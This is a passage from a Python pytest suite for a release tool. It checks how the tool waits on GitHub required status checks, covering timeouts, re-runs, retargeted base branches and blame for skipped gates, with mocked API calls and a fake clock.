        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        calls += 1
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(nodes))
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", clock)

    with pytest.raises(
        ReleaseError, match=r"no check became required within 45 minutes.*preview"
    ) as failure:
        _wait_for_required_checks("gh", "/tmp", 42)
    elapsed = clock() - start
    assert elapsed < timeouts.CI_WATCH
    assert elapsed >= timeouts.REQUIRED_CHECK_APPEAR
    message = str(failure.value)
    assert "still running after 45 minutes: preview" in message
    assert "required-checks configuration" not in message


def test_wait_for_required_checks_grace_never_outlives_the_appearance_cap(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A check finishing just before the cap does not buy a fresh grace window.

    ``test`` runs for 44 minutes and then finishes with no required check. The
    grace window would otherwise run five more minutes past that; the
    appearance cap ends the wait at 45 minutes from the first such poll.
    """
    running = [_check_node("test", required=False, done=False)]
    finished = [_check_node("test", required=False, done=True)]
    now = {"t": 1_000_000.0}
    first_poll: list[float] = []

    def clock() -> float:
        now["t"] += 10.0
        return now["t"]

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        if not first_poll:
            first_poll.append(now["t"])
        nodes = running if now["t"] - first_poll[0] < 44 * 60 else finished
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(nodes))
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", clock)

    with pytest.raises(ReleaseError, match="none are required") as exc_info:
        _wait_for_required_checks("gh", "/tmp", 42)
    assert now["t"] - first_poll[0] <= timeouts.REQUIRED_CHECK_APPEAR + 60
    # The 45-minute limit ended the wait, and the message says so.
    message = str(exc_info.value)
    assert "within 45 minutes" in message
    assert "within 5 minutes" not in message


_WAITER_EPOCH = 1_000_000.0


def _drive_waiter(
    monkeypatch: pytest.MonkeyPatch,
    now: dict[str, float],
    script: Callable[[float], list[dict[str, object]] | None],
    *,
    protection: CompletedProcessSpec | None = None,
) -> None:
    """Run the governed waiter on a fake clock against a scripted rollup.

    ``script`` maps the clock at each poll to that poll's check nodes, or to
    ``None`` for a null rollup. Only the waiter's sleeps advance ``now["t"]``,
    as real polling does, so after the wait ends ``now["t"]`` is the time it
    ended. ``protection`` replaces the branch-protection response.
    """
    protection_spec = protection or _protection_spec(protected=True)

    def clock() -> float:
        return now["t"]

    def fake_sleep(seconds: float) -> None:
        now["t"] += seconds

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _as_mock(protection_spec)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        nodes = script(now["t"])
        body = (
            _graphql_null_rollup_response()
            if nodes is None
            else _graphql_checks_response(nodes)
        )
        return _as_mock(CompletedProcessSpec(stdout=json.dumps(body)))

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", fake_sleep)
    monkeypatch.setattr("time.time", clock)
    _wait_for_required_checks("gh", "/tmp", 42)


def test_wait_for_required_checks_grace_counts_from_the_first_idle_poll(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The five-minute window starts at the first poll that sees nothing running.

    ``test`` runs for ten minutes and finishes with no required check. The
    release fails only once five full minutes have passed since the first
    poll that saw ``test`` finished, not five minutes after the last poll
    that saw it running, one poll interval earlier.
    """
    now = {"t": _WAITER_EPOCH}
    idle_since: list[float] = []

    def script(t: float) -> list[dict[str, object]]:
        if t - _WAITER_EPOCH < 600:
            return [_check_node("test", required=False, done=False)]
        if not idle_since:
            idle_since.append(t)
        return [_check_node("test", required=False, done=True)]

    with pytest.raises(ReleaseError, match="none are required") as exc_info:
        _drive_waiter(monkeypatch, now, script)
    assert now["t"] - idle_since[0] > check_window_mod.NO_CHECKS_GRACE
    assert "within 5 minutes" in str(exc_info.value)


def _protection_requiring(*names: str) -> CompletedProcessSpec:
    """A branch-protection response whose required checks are ``names``."""
    return CompletedProcessSpec(
        stdout=json.dumps({"required_status_checks": {"contexts": list(names)}})
    )


def test_wait_for_required_checks_times_a_replacement_run_from_its_own_start(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A pending check replaced by a new run of the same name gets a fresh limit.

    The required ``check`` is pending as run 1 for 40 minutes; with no
    completed poll between, run 2 of ``check`` replaces it and is pending
    until 70 minutes, then passes. Run 2 has been pending 30 minutes at most,
    under the 45-minute limit, so the release does not fail on time spent
    waiting for run 1.
    """
    now = {"t": _WAITER_EPOCH}

    def script(t: float) -> list[dict[str, object]]:
        elapsed = t - _WAITER_EPOCH
        node = _check_node("check", required=True, done=elapsed >= 4200)
        return [{**node, "databaseId": 1 if elapsed < 2400 else 2}]

    _drive_waiter(monkeypatch, now, script, protection=_protection_requiring("check"))
    assert now["t"] - _WAITER_EPOCH >= 4200


def test_wait_for_required_checks_follows_a_retargeted_base(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A pull request retargeted mid-wait is held to its new base's checks.

    ``main`` requires ``lint``; ``release`` requires ``check``. The first poll
    sees the PR on ``main`` with ``lint`` running. From the second poll the PR
    targets ``release``: ``lint`` has passed, and ``check`` appears, passed,
    only after four minutes, within the five-minute grace for a missing
    required check. Judged by ``main``'s rules the wait would end as soon as
    ``lint`` passed; judged by ``release``'s it ends once ``check`` has run.
    """
    now = {"t": _WAITER_EPOCH}
    polls: list[float] = []

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            required = "check" if "/branches/release/" in cmd[2] else "lint"
            return _as_mock(_protection_requiring(required))
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        polls.append(now["t"])
        if len(polls) == 1:
            nodes = [_check_node("lint", required=True, done=False)]
            return _as_mock(
                CompletedProcessSpec(stdout=json.dumps(_graphql_checks_response(nodes)))
            )
        nodes = [_check_node("lint", required=False, done=True)]
        if now["t"] - _WAITER_EPOCH >= 240:
            nodes.append(_check_node("check", required=True, done=True))
        body = _graphql_checks_response(nodes, base_ref="release")
        return _as_mock(CompletedProcessSpec(stdout=json.dumps(body)))

    def fake_sleep(seconds: float) -> None:
        now["t"] += seconds

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", fake_sleep)
    monkeypatch.setattr("time.time", lambda: now["t"])
    _wait_for_required_checks("gh", "/tmp", 42)
    assert now["t"] - _WAITER_EPOCH >= 240


def _rerun_check(elapsed: float, end: float, rerun_end: float) -> dict[str, object]:
    """Return the required ``check`` node ``elapsed`` seconds into the wait.

    ``check`` runs until ``end``, is listed as passed for one minute, then is
    re-run (the same name back to IN_PROGRESS) until ``rerun_end``, and
    passes. It stays listed throughout, as a check does on GitHub.
    """
    done = end <= elapsed < end + 60 or elapsed >= rerun_end
    return _check_node("check", required=True, done=done)


# The two limits a re-run of a listed required check restarts: ``pending``,
# the limit on a listed required check that stays pending, and ``missing``,
# the limit on a configured required check that is not listed.
_RERUN_LIMIT = pytest.mark.parametrize("limit", ["pending", "missing"])


@_RERUN_LIMIT
def test_wait_for_required_checks_rerun_restarts_the_required_check_limit(
    monkeypatch: pytest.MonkeyPatch, limit: str
) -> None:
    """A re-run of a listed required check restarts the 45-minute limit.

    Protection requires ``lint`` and ``check``. The first poll sees only a
    running non-required ``test``, which starts the appearance cap.

    ``pending``: ``check`` runs for 40 minutes, passes, and is re-run for 39
    more while ``lint`` re-runs across the pass. Each run of ``check`` is
    shorter than 45 minutes, so the release passes 80 minutes in.

    ``missing``: ``lint`` passes, ``check`` is not listed, and ``lint`` is
    re-run (back to pending) at 40 minutes. ``check`` is listed and passes 80
    minutes in. Each stretch with ``check`` missing and nothing running is
    shorter than 45 minutes, so the release passes.
    """
    now = {"t": _WAITER_EPOCH}
    running = _check_node("test", required=False, done=False)

    def script(t: float) -> list[dict[str, object]]:
        elapsed = t - _WAITER_EPOCH
        if elapsed < 60:
            return [running]
        test = _check_node("test", required=False, done=elapsed >= 80 * 60)
        lint_running = 40 * 60 <= elapsed < 41 * 60
        lint = _check_node("lint", required=True, done=not lint_running)
        if limit == "pending":
            return [test, lint, _rerun_check(elapsed, 40 * 60, 80 * 60)]
        if elapsed < 80 * 60:
            return [test, lint]
        return [test, lint, _check_node("check", required=True, done=True)]

    _drive_waiter(
        monkeypatch, now, script, protection=_protection_requiring("lint", "check")
    )
    assert now["t"] - _WAITER_EPOCH >= 80 * 60


@_RERUN_LIMIT
def test_wait_for_required_checks_required_limit_counts_from_the_last_rerun(
    monkeypatch: pytest.MonkeyPatch, limit: str
) -> None:
    """The 45-minute limit counts from the poll after a required check's re-run.

    Protection requires ``lint`` and ``check``; nothing else runs, so the
    five-minute grace window never applies once a required check is listed.

    ``pending``: ``check`` runs for ten minutes, passes for one while ``lint``
    re-runs, and is re-run and never finishes. ``missing``: ``lint`` passes,
    is re-run from minute 10 to 11, and passes; ``check`` is never listed.
    Either way the release fails 45 minutes after minute 11, not 45 minutes
    after the wait started.
    """
    now = {"t": _WAITER_EPOCH}

    def script(t: float) -> list[dict[str, object]]:
        elapsed = t - _WAITER_EPOCH
        lint_running = 10 * 60 <= elapsed < 11 * 60
        lint = _check_node("lint", required=True, done=not lint_running)
        if limit == "pending":
            return [lint, _rerun_check(elapsed, 10 * 60, float("inf"))]
        return [lint]

    expected = (
        r"stayed pending.*45 minutes.*: check\."
        if limit == "pending"
        else r"requires check, but no such check appeared.*45 minutes"
    )
    with pytest.raises(ReleaseError, match=expected):
        _drive_waiter(
            monkeypatch,
            now,
            script,
            protection=_protection_requiring("lint", "check"),
        )
    since_rerun = now["t"] - _WAITER_EPOCH - 11 * 60
    assert (
        timeouts.REQUIRED_CHECK_APPEAR
        <= since_rerun
        < timeouts.REQUIRED_CHECK_APPEAR + 30
    )


def test_wait_for_required_checks_appearance_cap_starts_at_the_first_listed_poll(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The 45-minute limit counts from the first poll that lists any check.

    The rollup is null for one minute; finished non-required checks are then
    listed for three minutes (the no-running-checks path), and a stuck
    ``preview`` after that. The release fails 45 minutes after the first
    non-null poll: not 45 minutes after the wait started, and not 45 minutes
    after ``preview`` first ran.
    """
    now = {"t": _WAITER_EPOCH}
    first_listed: list[float] = []

    def script(t: float) -> list[dict[str, object]] | None:
        elapsed = t - _WAITER_EPOCH
        if elapsed < 60:
            return None
        if not first_listed:
            first_listed.append(t)
        if elapsed < 240:
            return [_check_node("lint", required=False, done=True)]
        return [_check_node("preview", required=False, done=False)]

    with pytest.raises(
        ReleaseError, match=r"no check became required within 45 minutes.*preview"
    ):
        _drive_waiter(monkeypatch, now, script)
    elapsed = now["t"] - first_listed[0]
    # One poll interval (15 seconds) of slack; a cap started at construction
    # fails a minute early, one started by ``preview`` three minutes late.
    assert (
        timeouts.REQUIRED_CHECK_APPEAR <= elapsed < timeouts.REQUIRED_CHECK_APPEAR + 15
    )


def test_wait_for_required_checks_waits_for_a_configured_check_not_yet_listed(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A passed required check is not enough while protection requires another.

    Branch protection requires ``lint`` and ``check``. ``lint`` passes at
    once; ``check`` is gated on tests and is first listed ten minutes later.
    The release waits for it and passes once it does.
    """
    now = {"t": _WAITER_EPOCH}

    def script(t: float) -> list[dict[str, object]]:
        lint = _check_node("lint", required=True, done=True)
        if t - _WAITER_EPOCH < 600:
            return [lint]
        return [lint, _check_node("check", required=True, done=True)]

    _drive_waiter(
        monkeypatch, now, script, protection=_protection_requiring("lint", "check")
    )
    assert now["t"] - _WAITER_EPOCH >= 600


def test_wait_for_required_checks_restarts_the_missing_limit_while_one_runs(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The limit on a missing check counts from the last poll with none running.

    Protection requires ``lint``, ``check`` and ``docs``. ``lint`` passes;
    ``check`` and ``docs`` are missing for 40 minutes. ``check`` is then
    listed and runs for 10 minutes, passes, is re-run (back to IN_PROGRESS)
    for 10 more, and passes; it stays listed throughout. ``docs`` is listed
    and passes at 80 minutes. Each stretch with ``docs`` missing and no
    required check running is shorter than 45 minutes, so the release passes.
    """
    now = {"t": _WAITER_EPOCH}
    lint = _check_node("lint", required=True, done=True)

    def script(t: float) -> list[dict[str, object]]:
        elapsed = t - _WAITER_EPOCH
        if elapsed < 40 * 60:
            return [lint]
        listed = [lint, _rerun_check(elapsed, 50 * 60, 61 * 60)]
        if elapsed < 80 * 60:
            return listed
        return [*listed, _check_node("docs", required=True, done=True)]

    _drive_waiter(
        monkeypatch,
        now,
        script,
        protection=_protection_requiring("lint", "check", "docs"),
    )
    assert now["t"] - _WAITER_EPOCH >= 80 * 60


def test_wait_for_required_checks_fails_when_a_configured_check_never_appears(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A required check that never appears fails at the 45-minute limit, named."""
    now = {"t": _WAITER_EPOCH}

    def script(_t: float) -> list[dict[str, object]]:
        return [_check_node("lint", required=True, done=True)]

    with pytest.raises(
        ReleaseError, match=r"requires check, but no such check appeared.*45 minutes"
    ):
        _drive_waiter(
            monkeypatch, now, script, protection=_protection_requiring("lint", "check")
        )
    elapsed = now["t"] - _WAITER_EPOCH
    assert (
        timeouts.REQUIRED_CHECK_APPEAR <= elapsed < timeouts.REQUIRED_CHECK_APPEAR + 30
    )


def test_wait_for_required_checks_fails_when_a_required_check_never_finishes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A listed required check stuck pending fails at the 45-minute limit, named.

    ``check`` is required and listed, and sits IN_PROGRESS forever (a dead
    runner). The release fails 45 minutes after the first poll that saw it
    pending, naming the check and the limit, not at the 2-hour CI watch.
    """
    now = {"t": _WAITER_EPOCH}

    def script(_t: float) -> list[dict[str, object]]:
        return [
            _check_node("lint", required=True, done=True),
            _check_node("check", required=True, done=False),
        ]

    with pytest.raises(
        ReleaseError, match=r"stayed pending.*within 45 minutes.*: check\."
    ) as exc_info:
        _drive_waiter(monkeypatch, now, script)
    assert "lint" not in str(exc_info.value)
    elapsed = now["t"] - _WAITER_EPOCH
    assert (
        timeouts.REQUIRED_CHECK_APPEAR <= elapsed < timeouts.REQUIRED_CHECK_APPEAR + 30
    )


def test_wait_for_required_checks_rerun_required_check_gets_a_fresh_limit(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A required check that completes and is re-run starts its 45 minutes over.

    ``check`` runs for 40 minutes and completes while ``lint`` is still
    running, then is re-run: the same name goes back to IN_PROGRESS for 40
    more minutes and passes. Each run is shorter than 45 minutes, so the
    release passes, 80 minutes after ``check`` was first seen pending.
    """
    now = {"t": _WAITER_EPOCH}

    def script(t: float) -> list[dict[str, object]]:
        elapsed = t - _WAITER_EPOCH
        lint_done = elapsed >= 41 * 60
        check_done = 40 * 60 <= elapsed < 41 * 60 or elapsed >= 80 * 60
        return [
            _check_node("lint", required=True, done=lint_done),
            _check_node("check", required=True, done=check_done),
        ]

    _drive_waiter(monkeypatch, now, script)
    assert now["t"] - _WAITER_EPOCH >= 80 * 60


def test_wait_for_required_checks_same_name_check_that_is_not_required_is_missing(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A configured name listed only as a non-required check is still missing.

    Protection requires ``lint`` and ``check``. A ``check`` from another app
    than the one the rule pins is listed and passes, but GitHub marks it
    ``isRequired`` false: it does not satisfy the rule. The release keeps
    waiting and fails at the 45-minute limit, naming ``check``.
    """
    now = {"t": _WAITER_EPOCH}

    def script(_t: float) -> list[dict[str, object]]:
        return [
            _check_node("lint", required=True, done=True),
            _check_node("check", required=False, done=True),
        ]

    with pytest.raises(
        ReleaseError, match=r"requires check, but no such check appeared.*45 minutes"
    ):
        _drive_waiter(
            monkeypatch, now, script, protection=_protection_requiring("lint", "check")
        )
    elapsed = now["t"] - _WAITER_EPOCH
    assert elapsed >= timeouts.REQUIRED_CHECK_APPEAR


def test_wait_for_required_checks_reads_the_governance_of_the_pr_base(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The waiter probes the pull request's base branch, not ``main``.

    The pull request targets ``release-base``, which has no protection and
    no ruleset; only ``main`` requires ``lint`` and ``check``. Every check on
    the pull request passed, so the release proceeds instead of waiting 45
    minutes for ``main``'s ``check``, and no ``main`` endpoint is read.
    """
    probed: list[str] = []
    lint = _check_node("lint", required=False, done=True)

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if cmd[1] == "api" and cmd[2] != "graphql":
            probed.append(cmd[2])
            if cmd[2] == "repos/punt-labs/punt-kit/branches/main/protection":
                return _as_mock(_protection_requiring("lint", "check"))
            if _is_protection_call(cmd):
                return _protection_response(protected=False)
            return _ruleset_response(governed=False)
        body = _graphql_checks_response([lint], base_ref="release-base")
        return _as_mock(CompletedProcessSpec(stdout=json.dumps(body)))

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _never_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())
    _wait_for_required_checks("gh", "/tmp", 42)
    assert probed == [
        "repos/punt-labs/punt-kit/branches/release-base/protection",
        "repos/punt-labs/punt-kit/rules/branches/release-base",
    ]


def test_wait_for_required_checks_encodes_the_base_branch_in_rest_paths(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A base branch name is percent-encoded in the governance REST paths.

    ``#`` in ``release/v1#2`` would end the path and turn the rest into a URL
    fragment, so GitHub would answer for the branch ``release/v1``. The
    slash stays, as GitHub's branch endpoints accept it unencoded.
    """
    probed: list[str] = []
    lint = _check_node("lint", required=False, done=True)

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if cmd[1] == "api" and cmd[2] != "graphql":
            probed.append(cmd[2])
            if _is_protection_call(cmd):
                return _protection_response(protected=False)
            return _ruleset_response(governed=False)
        body = _graphql_checks_response([lint], base_ref="release/v1#2")
        return _as_mock(CompletedProcessSpec(stdout=json.dumps(body)))

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _never_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())
    _wait_for_required_checks("gh", "/tmp", 42)
    assert probed == [
        "repos/punt-labs/punt-kit/branches/release/v1%232/protection",
        "repos/punt-labs/punt-kit/rules/branches/release/v1%232",
    ]


def _run_waiter_once(
    monkeypatch: pytest.MonkeyPatch,
    nodes: list[dict[str, object]],
    *,
    has_next_page: bool = False,
) -> None:
    """Run the governed waiter against one fixed set of check nodes."""

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(
            _graphql_checks_response(nodes, has_next_page=has_next_page)
        )
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())
    _wait_for_required_checks("gh", "/tmp", 42)


def _skipped_gate_nodes(other_conclusion: str) -> list[dict[str, object]]:
    """A non-required ``test`` with ``other_conclusion`` and a skipped required gate."""
    return [
        {
            "name": "test",
            "isRequired": False,
            "conclusion": other_conclusion,
            "status": "COMPLETED",
        },
        {
            "name": "check",
            "isRequired": True,
            "conclusion": "SKIPPED",
            "status": "COMPLETED",
        },
    ]


@pytest.mark.parametrize(
    "conclusion", ["FAILURE", "TIMED_OUT", "STARTUP_FAILURE", "CANCELLED"]
)
def test_wait_for_required_checks_fails_a_required_gate_skipped_by_a_failure(
    monkeypatch: pytest.MonkeyPatch, conclusion: str
) -> None:
    """A required ``needs:`` gate skipped because its dependency failed fails.

    GitHub reports the gate COMPLETED with conclusion SKIPPED and isRequired
    true; that is not a pass when another check on the commit failed, timed
    out, failed to start, or was cancelled with no later run of the same name
    completing. GitHub skips a job whose ``needs:`` job was cancelled, as it
    does one whose ``needs:`` job failed.
    """
    with pytest.raises(ReleaseError, match=r"check.*skipped.*test"):
        _run_waiter_once(monkeypatch, _skipped_gate_nodes(conclusion))


@pytest.mark.parametrize("conclusion", ["ACTION_REQUIRED", "ERROR"])
def test_wait_for_required_checks_passes_a_skipped_gate_beside_a_non_failure(
    monkeypatch: pytest.MonkeyPatch, conclusion: str
) -> None:
    """A required check skipped by design passes beside a non-failing check.

    An optional job awaiting approval or an erroring optional status did not
    fail the job the gate depends on, so the skipped gate is not blamed on it.
    """
    _run_waiter_once(monkeypatch, _skipped_gate_nodes(conclusion))


# CheckRun databaseIds: GitHub assigns a later run a larger id.
_RUN = 10
_LATER_RUN = 20
_EARLIER_RUN = 5


# The workflow file each test workflow name stands for, by GitHub databaseId.
_WORKFLOW_IDS = {"CI": 101, "Docs": 102}

# The databaseIds of two executions (workflow runs) of one workflow file, such
# as its pull_request run and its push run on the same commit.
_EXECUTION = 7001
_OTHER_EXECUTION = 7002


def _run_node(
    name: str,
    conclusion: str | None,
    *,
    workflow: str = "CI",
    workflow_id: int | None = None,
    run_id: int = _RUN,
    execution: int = _EXECUTION,
) -> dict[str, object]:
    """A non-required CheckRun of ``workflow``; a None conclusion is still running.

    ``workflow_id`` is the workflow file's databaseId; None means the id
    ``_WORKFLOW_IDS`` gives ``workflow``. ``run_id`` is the CheckRun's own
    databaseId; ``execution`` is the databaseId of the workflow run it
    belongs to.
    """
    file_id = _WORKFLOW_IDS[workflow] if workflow_id is None else workflow_id
    return {
        "name": name,
        "isRequired": False,
        "conclusion": conclusion,
        "status": "COMPLETED" if conclusion else "IN_PROGRESS",
        "databaseId": run_id,
        "checkSuite": {
            "workflowRun": {
                "databaseId": execution,
                "workflow": {"databaseId": file_id, "name": workflow},
            }
        },
    }


def _skipped_gate(workflow: str = "CI") -> dict[str, object]:
    """The required ``check`` CheckRun of ``workflow``, skipped."""
    return {**_run_node("check", "SKIPPED", workflow=workflow), "isRequired": True}


def _gate_beside_cancel(*others: dict[str, object]) -> list[dict[str, object]]:
    """A cancelled CI ``test``, a skipped required CI ``check``, and ``others``."""
    return [_run_node("test", "CANCELLED"), _skipped_gate(), *others]


@pytest.mark.parametrize(
    ("broken_workflow", "fails"),
    [
        pytest.param("Docs", False, id="other-workflow"),
        pytest.param("CI", True, id="same-workflow"),
    ],
)
def test_wait_for_required_checks_blames_a_skipped_gate_on_its_own_workflow(
    monkeypatch: pytest.MonkeyPatch, broken_workflow: str, *, fails: bool
) -> None:
    """A skipped required CheckRun is blamed only on a failure in its workflow.

    A ``needs:`` job and the job it needs run in one workflow. A failed
    ``test`` in another workflow cannot have skipped the CI ``check``, so the
    gate passes as skipped by design; a failed ``test`` in CI fails it.
    """
    nodes = [_run_node("test", "FAILURE", workflow=broken_workflow), _skipped_gate()]
    if fails:
        with pytest.raises(ReleaseError, match=r"check.*skipped.*test"):
            _run_waiter_once(monkeypatch, nodes)
    else:
        _run_waiter_once(monkeypatch, nodes)


def test_wait_for_required_checks_ignores_a_failure_in_another_execution(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A failure in another run of the same workflow file does not blame a gate.

    A file triggered by both ``push`` and ``pull_request`` runs twice on one
    commit. A ``needs:`` job is skipped only by a job of its own run, so a
    ``test`` that failed in the push run cannot have skipped the
    pull-request run's ``check``: the gate passes as skipped by design.
    """
    nodes = [
        _run_node("test", "FAILURE", execution=_OTHER_EXECUTION),
        _skipped_gate(),
    ]
    _run_waiter_once(monkeypatch, nodes)


def test_wait_for_required_checks_a_later_execution_supersedes_a_cancel(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A cancel replaced by a success in a later run of its file is harmless.

    Blame is scoped to the gate's own run, but the replacement of a
    cancel-in-progress duplicate runs in another execution of the same file.
    Its later success still supersedes the cancelled ``test``, so the gate
    that the cancel skipped passes.
    """
    later = _run_node("test", "SUCCESS", run_id=_LATER_RUN, execution=_OTHER_EXECUTION)
    _run_waiter_once(monkeypatch, _gate_beside_cancel(later))


def _app_run(conclusion: str, *, app_id: int, run_id: int) -> dict[str, object]:
    """A non-required ``scan`` CheckRun of GitHub App ``app_id``, with no workflow."""
    return {
        "name": "scan",
        "isRequired": False,
        "conclusion": conclusion,
        "status": "COMPLETED",
        "databaseId": run_id,
        "checkSuite": {"workflowRun": None, "app": {"databaseId": app_id}},
    }


def test_wait_for_required_checks_one_app_does_not_supersede_anothers_cancel(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A same-name success from another GitHub App does not excuse a cancel.

    Neither app's ``scan`` runs in an Actions workflow, so the workflow id
    cannot tell them apart; the app id does. App 1's cancelled ``scan`` was
    not replaced by app 2's later success, so it explains the skipped
    required status ``check``.
    """
    nodes: list[dict[str, object]] = [
        _app_run("CANCELLED", app_id=1, run_id=_RUN),
        _app_run("SUCCESS", app_id=2, run_id=_LATER_RUN),
        {"context": "check", "isRequired": True, "state": "SKIPPED"},
    ]
    with pytest.raises(ReleaseError, match=r"check.*skipped.*scan"):
        _run_waiter_once(monkeypatch, nodes)


def test_wait_for_required_checks_blames_a_skipped_status_on_any_failure(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A skipped required status context is blamed on a failure anywhere.

    A status context carries no workflow, so any broken check on the commit
    explains it.
    """
    nodes: list[dict[str, object]] = [
        _run_node("test", "FAILURE", workflow="Docs"),
        {"context": "check", "isRequired": True, "state": "SKIPPED"},
    ]
    with pytest.raises(ReleaseError, match=r"check.*skipped.*test"):
        _run_waiter_once(monkeypatch, nodes)


def test_wait_for_required_checks_passes_a_skipped_gate_beside_a_superseded_cancel(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A cancelled check superseded by a later success in its workflow is harmless.

    A cancel-in-progress duplicate run leaves a cancelled ``test`` beside the
    later run's ``test`` in the same workflow, which has a larger databaseId
    and succeeded. The cancelled run did not skip the gate, so the gate passes.
    """
    later = _run_node("test", "SUCCESS", run_id=_LATER_RUN)
    _run_waiter_once(monkeypatch, _gate_beside_cancel(later))


def test_wait_for_required_checks_excuses_a_cancel_that_never_started(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A run cancelled while queued is superseded by a later-id success.

    GitHub gives a run cancelled before it started a null ``startedAt``. Its
    databaseId still orders it, so the later run's success excuses it and the
    skipped gate passes.
    """
    queued = {**_run_node("test", "CANCELLED"), "startedAt": None}
    later = _run_node("test", "SUCCESS", run_id=_LATER_RUN)
    _run_waiter_once(monkeypatch, [queued, _skipped_gate(), later])


@pytest.mark.parametrize(
    "other",
    [
        pytest.param(
            _run_node("test", "SUCCESS", workflow="Docs", run_id=_LATER_RUN),
            id="other-workflow-success",
        ),
        pytest.param(
            _run_node("test", "SUCCESS", workflow_id=999, run_id=_LATER_RUN),
            id="same-name-other-workflow-file",
        ),
        pytest.param(_run_node("test", "SKIPPED", run_id=_LATER_RUN), id="skipped"),
        pytest.param(_run_node("test", "NEUTRAL", run_id=_LATER_RUN), id="neutral"),
        pytest.param(
            _run_node("test", "SUCCESS", run_id=_EARLIER_RUN),
            id="earlier-success",
        ),
    ],
)
def test_wait_for_required_checks_a_cancel_not_superseded_skips_the_gate(
    monkeypatch: pytest.MonkeyPatch, other: dict[str, object]
) -> None:
    """Only a later success of the same workflow's same-name check excuses a cancel.

    A same-name success from another workflow (including another workflow file
    that shares the name ``CI``), a skipped or neutral run of the same
    workflow, or a success with a smaller databaseId than the cancelled run
    did not supersede it, so the cancelled ``test`` explains the skipped gate.
    """
    with pytest.raises(ReleaseError, match=r"check.*skipped.*test"):
        _run_waiter_once(monkeypatch, _gate_beside_cancel(other))


def test_wait_for_required_checks_fails_a_gate_beside_two_cancelled_runs(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A cancelled check whose only same-name peer was also cancelled is broken.

    Two cancelled runs of ``test`` do not supersede each other: neither
    completed, so the skipped gate is blamed on them.
    """
    nodes = _skipped_gate_nodes("CANCELLED")
    nodes.append(
        {
            "name": "test",
            "isRequired": False,
            "conclusion": "CANCELLED",
            "status": "COMPLETED",
        }
    )
    with pytest.raises(ReleaseError, match=r"check.*skipped.*test"):
        _run_waiter_once(monkeypatch, nodes)


def _gate_beside_rerun(rerun: str | None) -> list[dict[str, object]]:
    """A cancelled CI ``test``, its re-run ending in ``rerun``, and a skipped gate.

    A None ``rerun`` means the re-run of ``test`` is still in progress.
    """
    return _gate_beside_cancel(_run_node("test", rerun, run_id=_LATER_RUN))


@pytest.mark.parametrize(
    ("rerun", "fails"),
    [
        pytest.param("SUCCESS", False, id="rerun-succeeds"),
        pytest.param("FAILURE", True, id="rerun-fails"),
    ],
)
def test_wait_for_required_checks_waits_for_the_rerun_of_a_cancelled_check(
    monkeypatch: pytest.MonkeyPatch, rerun: str, *, fails: bool
) -> None:
    """A cancelled check whose re-run is pending defers the skipped-gate verdict.

    The cancelled CI ``test`` has a re-run of the same workflow in progress
